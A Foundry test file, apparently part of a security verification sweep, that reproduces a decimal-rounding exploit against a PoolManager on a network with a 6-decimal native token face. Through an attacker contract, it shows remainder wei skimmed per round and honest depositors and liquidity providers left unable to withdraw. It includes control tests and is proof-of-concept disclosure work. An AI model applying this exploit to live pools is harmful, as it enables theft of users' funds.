// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.26;

// Verifier test (cycle 47, verify-precompile-sweep-1). Local model of the network feature:
// an ERC-20 "face" whose balanceOf is floor(native / unit) and whose transfer moves native.

import {Test} from "forge-std/Test.sol";
import {Vm} from "forge-std/Vm.sol";
import {MockERC20} from "solmate/src/test/utils/mocks/MockERC20.sol";
import {PoolManager} from "../src/PoolManager.sol";
import {IPoolManager} from "../src/interfaces/IPoolManager.sol";
import {IHooks} from "../src/interfaces/IHooks.sol";
import {IUnlockCallback} from "../src/interfaces/callback/IUnlockCallback.sol";
import {Currency} from "../src/types/Currency.sol";
import {PoolKey} from "../src/types/PoolKey.sol";
import {BalanceDelta} from "../src/types/BalanceDelta.sol";
import {ModifyLiquidityParams} from "../src/types/PoolOperation.sol";
import {ClaimHolder, Rounder, Pusher} from "./V1Actors.sol";

/// Local stand-in for the network's native face. `unit` = 1e12 models Arc (6-decimal face over an
/// 18-decimal native balance); `unit` = 1 models an 18-decimal face (control).
contract FaceModel {
    Vm internal constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    uint256 public immutable unit;

    constructor(uint256 _unit) {
        unit = _unit;
    }

    function decimals() external view returns (uint8) {
        return unit == 1 ? 18 : 6;
    }

    function balanceOf(address a) external view returns (uint256) {
        return a.balance / unit;
    }

    /// Moves v * unit wei of native from the caller to `to` without running code at `to`.
    /// Done with a pranked CREATE + SELFDESTRUCT so the move is an ordinary journaled value transfer
    /// (vm.deal is not rolled back when the enclosing call reverts, which would falsify revert paths).
    function transfer(address to, uint256 v) external returns (bool) {
        uint256 w = v * unit;
        require(msg.sender.balance >= w, "face: insufficient");
        if (to != msg.sender && w != 0) {
            vm.prank(msg.sender);
            new Pusher{value: w}(payable(to));
        }
        return true;
    }
}

/// Honest liquidity provider in a native/ERC-20 pool that has no hook and no attacker token.
contract LpHolder is IUnlockCallback {
    IPoolManager internal immutable pm;
    PoolKey internal key;

    constructor(IPoolManager _pm, PoolKey memory _key) {
        pm = _pm;
        key = _key;
    }

    receive() external payable {}

    function modify(int256 liquidityDelta) external payable {
        pm.unlock(abi.encode(liquidityDelta));
    }

    function unlockCallback(bytes calldata data) external returns (bytes memory) {
        require(msg.sender == address(pm), "pm only");
        int256 liq = abi.decode(data, (int256));
        (BalanceDelta d,) = pm.modifyLiquidity(
            key, ModifyLiquidityParams({tickLower: -600, tickUpper: 600, liquidityDelta: liq, salt: bytes32(0)}), ""
        );
        int128 a0 = d.amount0();
        int128 a1 = d.amount1();
        if (a0 < 0) {
            pm.sync(key.currency0);
            pm.settle{value: uint128(-a0)}();
        } else if (a0 > 0) {
            pm.take(key.currency0, address(this), uint128(a0));
        }
        if (a1 < 0) {
            pm.sync(key.currency1);
            MockERC20(Currency.unwrap(key.currency1)).transfer(address(pm), uint128(-a1));
            pm.settle();
        } else if (a1 > 0) {
            pm.take(key.currency1, address(this), uint128(a1));
        }
        return "";
    }
}

contract V1ArcFaceTest is Test {
    address internal constant FACE = 0x3600000000000000000000000000000000000000;
    uint256 internal constant UNIT = 1e12;

    PoolManager internal pm;
    ClaimHolder internal honest;
    Rounder internal att;
    address internal attackerEoa = makeAddr("ordinary account");

    function _setUp(uint256 unit) internal {
        FaceModel model = new FaceModel(unit);
        vm.etch(FACE, address(model).code);
        // owner is an unrelated address; no protocol fee controller is ever set
        pm = new PoolManager(makeAddr("owner"));
        honest = new ClaimHolder(IPoolManager(address(pm)));
        vm.deal(attackerEoa, 100 ether);
        vm.prank(attackerEoa);
        att = new Rounder{value: 20 * UNIT}(IPoolManager(address(pm)), FACE, unit);
        assertEq(FaceModel(FACE).unit(), unit);
    }

    function _deposit(uint256 n) internal {
        vm.deal(address(this), n);
        honest.deposit{value: n}();
        assertEq(honest.claim(), n);
        assertEq(address(pm).balance, n);
    }

    // ---- reproduction, single round -------------------------------------------------------------

    function _single(uint256 n) internal {
        _setUp(UNIT);
        _deposit(n);
        uint256 rem = n % UNIT;
        uint256 before = address(att).balance;
        uint256 feed = att.completingFeed();
        assertEq(feed, UNIT - rem);

        vm.prank(attackerEoa);
        att.once(feed, 1);

        assertEq(att.lastPaid(), 1, "settle credited one face unit");
        assertEq(address(att).balance, before + rem, "attacker gained the remainder");
        assertEq(address(pm).balance, n - rem, "manager lost the remainder");
        assertEq(honest.claim(), n, "claim unchanged");

        // the honest holder cannot withdraw the whole claim any more
        vm.expectRevert();
        honest.withdraw(n);
        // what is left can still be withdrawn; `rem` wei stay unbacked
        honest.withdraw(n - rem);
        assertEq(address(honest).balance, n - rem);
        assertEq(honest.claim(), rem);
        assertEq(address(pm).balance, 0);
    }

    function test_single_5e11() public {
        _single(5e11);
    }

    function test_single_1p5e18_plus_777000000001() public {
        _single(1.5e18 + 777000000001);
    }

    /// Bound of one round: the gain equals N mod unit, never more.
    function testFuzz_single_gain_is_remainder(uint256 n) public {
        n = bound(n, 1, 1e30);
        vm.assume(n % UNIT != 0);
        _single(n);
    }

    // ---- controls -------------------------------------------------------------------------------

    /// One wei short: settle credits nothing, taking a unit leaves an open delta, the whole call reverts.
    function test_control_one_wei_short() public {
        _setUp(UNIT);
        uint256 n = 1.5e18 + 777000000001;
        _deposit(n);
        uint256 before = address(att).balance;
        uint256 feed = att.completingFeed() - 1;
        vm.prank(attackerEoa);
        vm.expectRevert(IPoolManager.CurrencyNotSettled.selector);
        att.once(feed, 1);
        assertEq(address(att).balance, before);
        honest.withdraw(n);
        assertEq(address(honest).balance, n);
        assertEq(honest.claim(), 0);
    }

    /// Same with the 5e11 deposit: the manager holds 1e12 - 1 wei, so the face transfer itself fails.
    function test_control_one_wei_short_5e11() public {
        _setUp(UNIT);
        _deposit(5e11);
        uint256 before = address(att).balance;
        uint256 feed = att.completingFeed() - 1;
        vm.prank(attackerEoa);
        vm.expectRevert();
        att.once(feed, 1);
        assertEq(address(att).balance, before);
        honest.withdraw(5e11);
        assertEq(address(honest).balance, 5e11);
        assertEq(honest.claim(), 0);
    }

    /// One wei short and taking nothing: the attacker just loses the feed, honest user unaffected.
    function test_control_one_wei_short_take_zero() public {
        _setUp(UNIT);
        _deposit(5e11);
        uint256 before = address(att).balance;
        uint256 feed = att.completingFeed() - 1;
        vm.prank(attackerEoa);
        att.once(feed, 0);
        assertEq(att.lastPaid(), 0);
        assertEq(address(att).balance, before - feed);
        honest.withdraw(5e11);
        assertEq(honest.claim(), 0);
    }

    /// 18-decimal face (unit = 1): each wei pushed is credited as one face unit, gain is zero.
    function test_control_18_decimal_face() public {
        _setUp(1);
        _deposit(5e11);
        uint256 before = address(att).balance;
        vm.prank(attackerEoa);
        att.once(1, 1);
        assertEq(att.lastPaid(), 1);
        assertEq(address(att).balance, before, "no gain");
        assertEq(address(pm).balance, 5e11);
        honest.withdraw(5e11);
        assertEq(address(honest).balance, 5e11);
    }

    /// Control with teeth for the assertions above: with the 18-decimal face the "gain" assertion of
    /// _single must fail. Expected to FAIL when run (kept out of the passing set by its name).
    function test_NEGCTL_single_must_fail_on_18_decimal_face() public {
        _setUp(1);
        _deposit(5e11);
        uint256 before = address(att).balance;
        vm.prank(attackerEoa);
        att.once(1, 1);
        assertEq(address(att).balance, before + 5e11, "attacker gained the remainder");
    }

    // ---- extension: self-generated rounds -------------------------------------------------------

    /// The manager's native balance is an exact multiple of the unit (no remainder to skim). The attacker
    /// creates the remainder itself with take(native, 1). Each round nets unit - 1 wei.
    function test_many_rounds_no_initial_remainder() public {
        _setUp(UNIT);
        _deposit(1 ether);
        uint256 before = address(att).balance;
        uint256 rounds = 25;
        vm.prank(attackerEoa);
        att.many(rounds);
        assertEq(address(att).balance, before + rounds * (UNIT - 1), "gain per round = unit - 1");
        assertEq(address(pm).balance, 1 ether - rounds * (UNIT - 1));
        assertEq(honest.claim(), 1 ether);
        vm.expectRevert();
        honest.withdraw(1 ether);
        honest.withdraw(address(pm).balance);
        assertEq(honest.claim(), rounds * (UNIT - 1), "unbacked part of the honest claim");
    }

    function test_many_rounds_gas() public {
        _setUp(UNIT);
        _deposit(1 ether);
        vm.prank(attackerEoa);
        uint256 g = gasleft();
        att.many(100);
        g = g - gasleft();
        emit log_named_uint("gas for 100 rounds (execution only)", g);
        emit log_named_uint("gas per round", g / 100);
        emit log_named_uint("gain per round (wei)", UNIT - 1);
    }

    function test_control_many_rounds_18_decimal_face() public {
        _setUp(1);
        _deposit(1 ether);
        uint256 before = address(att).balance;
        vm.prank(attackerEoa);
        att.many(25);
        assertEq(address(att).balance, before, "no gain with unit = 1");
        honest.withdraw(1 ether);
    }

    // ---- victim is a liquidity provider in a pool the attacker has no part in ----------------------

    function test_victim_is_lp_in_native_pool() public {
        _setUp(UNIT);
        MockERC20 tok = new MockERC20("Honest", "HON", 18);
        PoolKey memory key = PoolKey({
            currency0: Currency.wrap(address(0)),
            currency1: Currency.wrap(address(tok)),
            fee: 3000,
            tickSpacing: 60,
            hooks: IHooks(address(0))
        });
        pm.initialize(key, 79228162514264337593543950336); // price 1
        LpHolder lp = new LpHolder(IPoolManager(address(pm)), key);
        tok.mint(address(lp), 100 ether);
        vm.deal(address(lp), 100 ether);
        lp.modify(1_000_000_000_000_000_123); // liquidity chosen so the native amount is not a unit multiple
        uint256 n = address(pm).balance;
        uint256 rem = n % UNIT;
        assertGt(rem, 0);
        uint256 lpNativeBefore = address(lp).balance;

        uint256 before = address(att).balance;
        uint256 feed = att.completingFeed();
        vm.prank(attackerEoa);
        att.once(feed, 1);
        assertEq(address(att).balance, before + rem);
        emit log_named_uint("pool native before", n);
        emit log_named_uint("attacker gain", rem);

        // removing all liquidity now fails: the manager cannot pay the native side in full
        vm.expectRevert();
        lp.modify(-1_000_000_000_000_000_123);
        // sanity: the same removal succeeds when the attack did not happen (checked in the control below)
        lpNativeBefore;
    }

    function test_control_lp_withdraws_without_attack() public {
        _setUp(UNIT);
        MockERC20 tok = new MockERC20("Honest", "HON", 18);
        PoolKey memory key = PoolKey({
            currency0: Currency.wrap(address(0)),
            currency1: Currency.wrap(address(tok)),
            fee: 3000,
            tickSpacing: 60,
            hooks: IHooks(address(0))
        });
        pm.initialize(key, 79228162514264337593543950336);
        LpHolder lp = new LpHolder(IPoolManager(address(pm)), key);
        tok.mint(address(lp), 100 ether);
        vm.deal(address(lp), 100 ether);
        lp.modify(1_000_000_000_000_000_123);
        lp.modify(-1_000_000_000_000_000_123);
    }
}
